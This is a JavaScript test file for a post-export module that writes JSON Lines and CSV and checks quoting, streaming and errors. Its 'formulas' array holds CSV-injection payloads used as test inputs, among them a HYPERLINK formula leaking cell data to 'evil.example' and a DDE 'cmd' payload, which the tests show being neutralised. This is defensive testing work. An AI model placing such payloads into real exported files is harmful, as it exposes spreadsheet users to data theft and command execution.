import { test } from 'node:test';
import assert from 'node:assert/strict';
import { Writable } from 'node:stream';
import { csvCell, csvRecord, jsonLine, exportPosts, CSV_HEADER, CSV_COLUMNS } from '../../src/export/index.js';
import { ConfigError } from '../../src/contracts.js';

/** @returns {import('../../src/contracts.js').Post} */
const post = (over = {}) => ({
  source: 'mastodon',
  id: 'social.example:1001',
  url: 'https://social.example/@bob/1001',
  author: 'bob@social.example',
  text: 'Hello, "world"\nsecond line',
  createdAt: '2025-01-02T03:04:05.000Z',
  lang: 'en',
  counts: { likes: 2, reposts: 1, replies: 0 },
  links: ['https://example.org/a', 'https://example.org/b'],
  tags: ['nodejs', 'sqlite'],
  ...over,
});

/** Splits one CSV record into cells (quoted cells only, as this module writes them). */
function parseCsvLine(line) {
  const cells = [];
  let i = 0;
  while (i < line.length) {
    assert.equal(line[i], '"', `cell must start with a quote: ${line}`);
    let cell = '';
    i += 1;
    for (;;) {
      if (line[i] === '"' && line[i + 1] === '"') { cell += '"'; i += 2; continue; }
      if (line[i] === '"') { i += 1; break; }
      cell += line[i];
      i += 1;
    }
    cells.push(cell);
    if (line[i] === ',') i += 1;
  }
  return cells;
}

test('JSON Lines: one post per line, parseable, all fields kept', () => {
  const line = jsonLine(post());
  assert.ok(line.endsWith('\n'));
  assert.equal(line.indexOf('\n'), line.length - 1, 'no newline inside the record');
  assert.deepEqual(JSON.parse(line), post());
});

test('CSV: header and record have the same columns in the same order', () => {
  assert.deepEqual(parseCsvLine(CSV_HEADER.trimEnd()), [...CSV_COLUMNS]);
  const cells = parseCsvLine(csvRecord(post()).trimEnd());
  assert.equal(cells.length, CSV_COLUMNS.length);
  assert.equal(cells[CSV_COLUMNS.indexOf('text')], 'Hello, "world"\nsecond line');
  assert.equal(cells[CSV_COLUMNS.indexOf('links')], 'https://example.org/a https://example.org/b');
  assert.equal(cells[CSV_COLUMNS.indexOf('likes')], '2');
});

test('CSV: every cell is quoted and quotes are doubled', () => {
  assert.equal(csvCell('say "hi"'), '"say ""hi"""');
  assert.equal(csvCell('plain'), '"plain"');
  assert.equal(csvCell(null), '""');
  assert.equal(csvCell(undefined), '""');
  assert.equal(csvCell(0), '"0"');
});

const formulas = [
  '=HYPERLINK("https://evil.example/?x="&A1,"click")',
  '+cmd|" /C calc"!A0',
  '-2+3',
  '@SUM(1+1)',
  '\t=1+1',
  '\r=1+1',
  '  =1+1',
];
for (const value of formulas) {
  test(`CSV neutralises a formula: ${JSON.stringify(value).slice(0, 40)}`, () => {
    const cell = csvCell(value);
    assert.equal(cell, `"'${value.replaceAll('"', '""')}"`);
  });
}

test('CSV: a formula in text, author or tag is not a live cell', () => {
  const line = csvRecord(post({ text: '=1+1', author: '@evil', tags: ['=x'] })).trimEnd();
  const cells = parseCsvLine(line);
  assert.equal(cells[CSV_COLUMNS.indexOf('text')], "'=1+1");
  assert.equal(cells[CSV_COLUMNS.indexOf('author')], "'@evil");
  assert.equal(cells[CSV_COLUMNS.indexOf('tags')], "'=x");
});

test('CSV: ordinary text that only contains a formula character is unchanged', () => {
  assert.equal(csvCell('a = b'), '"a = b"');
  assert.equal(csvCell('x-ray'), '"x-ray"');
});

test('CSV: lang null becomes an empty cell', () => {
  const cells = parseCsvLine(csvRecord(post({ lang: null })).trimEnd());
  assert.equal(cells[CSV_COLUMNS.indexOf('lang')], '');
});

/** A writable that keeps what it was given. Full on the first write when `highWaterMark` is 0. */
function collector() {
  const chunks = [];
  const out = new Writable({
    highWaterMark: 4,
    write(chunk, _enc, cb) { chunks.push(chunk.toString()); cb(); },
  });
  return { out, text: () => chunks.join('') };
}

test('exportPosts writes JSON Lines through a stream and returns the count', async () => {
  const { out, text } = collector();
  const posts = [post(), post({ id: 'social.example:1002', text: 'second' })];
  const count = await exportPosts({ posts, format: 'jsonl', out: /** @type {any} */ (out) });
  out.end();
  await new Promise((r) => out.on('finish', r));
  assert.equal(count, 2);
  const lines = text().trim().split('\n').map((l) => JSON.parse(l));
  assert.deepEqual(lines.map((p) => p.id), ['social.example:1001', 'social.example:1002']);
});

test('exportPosts writes the CSV header even for no posts', async () => {
  const { out, text } = collector();
  const count = await exportPosts({ posts: [], format: 'csv', out: /** @type {any} */ (out) });
  out.end();
  await new Promise((r) => out.on('finish', r));
  assert.equal(count, 0);
  assert.equal(text(), CSV_HEADER);
});

test('exportPosts accepts any iterable, such as the store generator', async () => {
  function* gen() { yield post(); yield post({ id: 'x:2' }); }
  const { out, text } = collector();
  const count = await exportPosts({ posts: gen(), format: 'csv', out: /** @type {any} */ (out) });
  out.end();
  await new Promise((r) => out.on('finish', r));
  assert.equal(count, 2);
  assert.equal(text().split('\r\n').length, 4, 'header, two records, final empty part');
});

test('exportPosts rejects an unknown format', async () => {
  const { out } = collector();
  await assert.rejects(
    exportPosts({ posts: [], format: 'xml', out: /** @type {any} */ (out) }),
    ConfigError,
  );
});

test('exportPosts reports a stream error instead of waiting forever', async () => {
  const out = new Writable({
    highWaterMark: 1,
    write(_chunk, _enc, cb) { cb(new Error('disk full')); },
  });
  function* many() { for (let i = 0; i < 5; i += 1) yield post({ id: `x:${i}` }); }
  await assert.rejects(exportPosts({ posts: many(), format: 'jsonl', out: /** @type {any} */ (out) }), /disk full/);
});
